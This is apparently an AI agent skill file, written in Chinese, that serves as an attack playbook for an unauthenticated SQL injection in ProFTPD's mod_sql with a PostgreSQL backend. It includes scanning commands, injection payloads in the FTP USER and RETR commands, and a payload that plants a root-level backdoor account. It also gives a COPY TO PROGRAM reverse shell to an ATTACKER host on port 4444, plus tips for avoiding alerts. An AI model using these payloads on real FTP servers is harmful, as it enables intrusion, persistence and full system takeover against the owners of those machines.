---
name: proftpd-modsql-sqli-bypass
aliases: ["ftp登录框能注入吗", "不登录就换成别的账号", "ftp用户名参数注入绕过", "老ftp服务能不能打"]
description: "Use when 打 ProFTPD mod_sql：未认证 SQLi 换用户。"
version: 1.0.0
tags: [proftpd, mod-sql, sqllog, sqlnamedquery, is-escaped-text, cwe-89, sqli, unauth, auth-bypass, backdoor-user, ftp, ftp-21, postgresql, zeropath, 42167]
---

# ProFTPD mod_sql 未认证 SQLi → 后门用户 / RCE（CVE-2026-42167）

## 前置（三条件同时成立）

1. `mod_sql` 已加载，后端是 PostgreSQL（MySQL/sqlite 需改注入语句）
2. 配了 `SQLLog` 或 `SQLNamedQuery`
3. 查询模板里用了 `%U`（原用户名）或 `%{basename}`（文件名分量）

判定：
```bash
# 版本 + mod_sql
nmap -sV -p21 --script=banner T
nc T 21    # → 220 ProFTPD 1.3.x Server ready
```

配置面探测（能读配置时）：
```bash
grep -nE 'SQLLog|SQLNamedQuery|mod_sql' /etc/proftpd/*.conf /etc/proftpd/conf.d/*
```

## 根因

`is_escaped_text()` 纯语法判断：

```c
/* 伪代码：实际逻辑 */
if (s[0] == '\'' && s[len-1] == '\'' && no_internal_quote(s))
    return TRUE;   /* 当作"已被可信代码转义"，跳过 escape */
```

它分不出「真被可信代码转义过」与「攻击者构造得看起来像」。
所以任何**首尾单引号、内部无单引号**的值都直接拼进 SQL。

## Payload

用户名位置（FTP `USER` 命令）：

```
USER '|| (SELECT 1) ||'
```

文件名位置（`%{basename}`）：

```
RETR '||(SELECT pg_sleep(5))||'
```

注入后门用户（PostgreSQL，最常见打法）：

```sql
'|| (INSERT INTO ftp_users (userid, passwd, uid, gid, homedir, shell) 
     VALUES ('backdoor','<HASH>',0,0,'/','/bin/sh')) ||'
```

→ 拼进 `SQLLog` 后：`INSERT INTO ftp_log (user, ...) VALUES (''||(INSERT ...)||', ...)`
→ 后门用户落进认证表 → 直接用 FTP 客户端登录 → uid=0 拿到 root shell（若 homedir=/ 且 shell 是二进制）

数据库主机 RCE（PostgreSQL 超管）：
```sql
'|| (COPY (SELECT '') TO PROGRAM 'bash -c "bash -i >& /dev/tcp/ATTACKER/4444 0>&1"') ||'
```

## 判据

**L1（时序）**：
```
USER '||(SELECT pg_sleep(5))||'
PASS x
→ 响应延迟 ≈ 5s 而非立即 530
```

**L2（回显）**：注 `SELECT 1/0` → 服务端返回 SQL 错误（proftpd 会把 mod_sql 错误写进 530 响应）

**L3（落地）**：注入后门用户 → `ftp backdoor@T` 登录成功 → `id` 回 `uid=0`

## 坑

- `is_escaped_text()` 会先做一次**长度与字符集校验**：含 NUL、超长（>512）会被拒，payload 要短。
- MySQL 后端：用 `'||(SELECT ...)||'` 在 MySQL 里是逻辑或，不是字符串拼接 → 要改成 `' OR (SELECT ...) -- `，而这就带内部单引号了，会被 escape。所以 MySQL/sqlite 路由要靠 `%{basename}` 位置（文件名可不带引号）。
- 目标若没开 `SQLLog`，但开了 `SQLNamedQuery` + `SQLAuthenticate` → 打认证查询，直接从用户表注。
- **先测时序，不要上来就注后门用户**：注进认证表失败会留脏数据，且可能触发告警。

## 关联

`sqli-manual`、`mssql-stacked-query-takeover`、`infra-credential-replay`、`2026-multi-product-1day-pack`。
